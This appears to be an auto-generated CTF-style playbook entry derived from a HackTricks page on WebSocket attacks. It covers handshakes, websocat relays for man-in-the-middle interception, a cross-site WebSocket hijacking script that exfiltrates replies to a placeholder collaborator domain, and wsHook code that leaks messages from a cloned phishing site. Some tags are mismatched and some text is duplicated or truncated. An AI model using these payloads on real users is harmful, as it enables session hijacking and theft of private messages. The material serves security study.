# WebSocket Attacks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64B6D96E59CC3F10`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/websocket-attacks.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/websocket-attacks.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

WebSocket connections are established through an initial HTTP handshake and are designed to be long-lived, allowing for bidirectional messaging at any time without the need for a transactional system. This makes WebSockets particularly advantageous for applications requiring low latency or server-initiated communication, such as live financial data streams.

## Concept

WebSocket connections are established through an initial HTTP handshake and are designed to be long-lived, allowing for bidirectional messaging at any time without the need for a transactional system. This makes WebSockets particularly advantageous for applications requiring low latency or server-initiated communication, such as live financial data streams.

## Objective

Reproduce the documented solution for WebSocket Attacks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Establishment of WebSocket Connections
- Establishment of WebSocket Connections (command 2)
- Linux console
- Linux console (command 2)

## Tools

burpsuite, python, file

## Phases

### analysis: Establishment of WebSocket Connections

A detailed explanation on establishing WebSocket connections can be accessed here. In summary, WebSocket connections are usually initiated via client-side JavaScript as shown below: The wss protocol signifies a WebSocket connection secured with TLS, whereas ws indicates an unsecured connection. During the connection establishment, a handshake is performed between the browser and server over HTTP. The handshake process involves the browser sending a request and the server responding, as illustrat

```javascript
var ws = new WebSocket("wss://normal-website.com/ws");
```

**Expected:** HTTP/1.1 101 Switching Protocols
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=

### analysis: Establishment of WebSocket Connections (command 2)

A detailed explanation on establishing WebSocket connections can be accessed here. In summary, WebSocket connections are usually initiated via client-side JavaScript as shown below: The wss protocol signifies a WebSocket connection secured with TLS, whereas ws indicates an unsecured connection. During the connection establishment, a handshake is performed between the browser and server over HTTP. The handshake process involves the browser sending a request and the server responding, as illustrat

```javascript
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
```

**Expected:** HTTP/1.1 101 Switching Protocols
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=

### analysis: Linux console

You can use websocat to establish a raw connection with a websocket. Or to create a websocat server:

```bash
websocat --insecure wss://{target_ip}:8000 -v
```

### analysis: Linux console (command 2)

You can use websocat to establish a raw connection with a websocket. Or to create a websocat server:

```bash
websocat -s 0.0.0.0:8000 #Listen in port 8000
```

### analysis: MitM websocket connections

If you find that clients are connected to a HTTP websocket from your current local network you could try an ARP Spoofing Attack to perform a MitM attack between the client and the server.\ Once the client is trying to connect to you can then use:

```bash
websocat -E --insecure --text ws-listen:0.0.0.0:8000 wss://{target_ip}:8000 -v
```

### exploitation: Simple Attack

Note that when establishing a websocket connection the cookie is sent to the server. The server might be using it to relate each specific user with his websocket session based on the sent cookie. Then, if for example the websocket server sends back the history of the conversation of a user if a msg with "READY" is sent, then a simple XSS establishing the connection (the cookie will be sent automatically to authorise the victim user) sending "READY" will be able to retrieve the history of the con

Documented artifact:

websocket = new WebSocket('wss://your-websocket-URL')
websocket.onopen = start
websocket.onmessage = handleReply
function start(event) {
  websocket.send("READY"); //Send the message to retreive confidential information
}
function handleReply(event) {
  //Exfiltrate the confidential information to attackers server
  fetch('https://your-collaborator-domain/?'+event.data, {mode: 'no-cors'})
}

### analysis: Stealing data from user

Copy the web application you want to impersonate (the .html files for example) and inside the script where the websocket communication is occurring add this code: Now download the wsHook.js file from https://github.com/skepticfx/wshook and save it inside the folder with the web files.\ Exposing the web application and making a user connect to it you will be able to steal the sent and received messages via websocket:

```javascript
//This is the script tag to load the websocket hooker

//These are the functions that are gonig to be executed before a message
//is sent by the client or received from the server
//These code must be between some  tags or inside a .js file
wsHook.before = function(data, url) {
    var xhttp = new XMLHttpRequest();
    xhttp.open("GET", "client_msg?m="+data, true);
    xhttp.send();
}
wsHook.after = function(messageEvent, url, wsObject) {
    var xhttp = new XMLHttpRequest();
    xhttp.open("GET", "server_msg?m="+messageEvent.data, true);
    xhttp.send();
    return messageEvent;
}
```

### analysis: Stealing data from user (command 2)

Copy the web application you want to impersonate (the .html files for example) and inside the script where the websocket communication is occurring add this code: Now download the wsHook.js file from https://github.com/skepticfx/wshook and save it inside the folder with the web files.\ Exposing the web application and making a user connect to it you will be able to steal the sent and received messages via websocket:

```javascript
sudo python3 -m http.server 80
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/websocket-attacks.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/websocket-attacks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
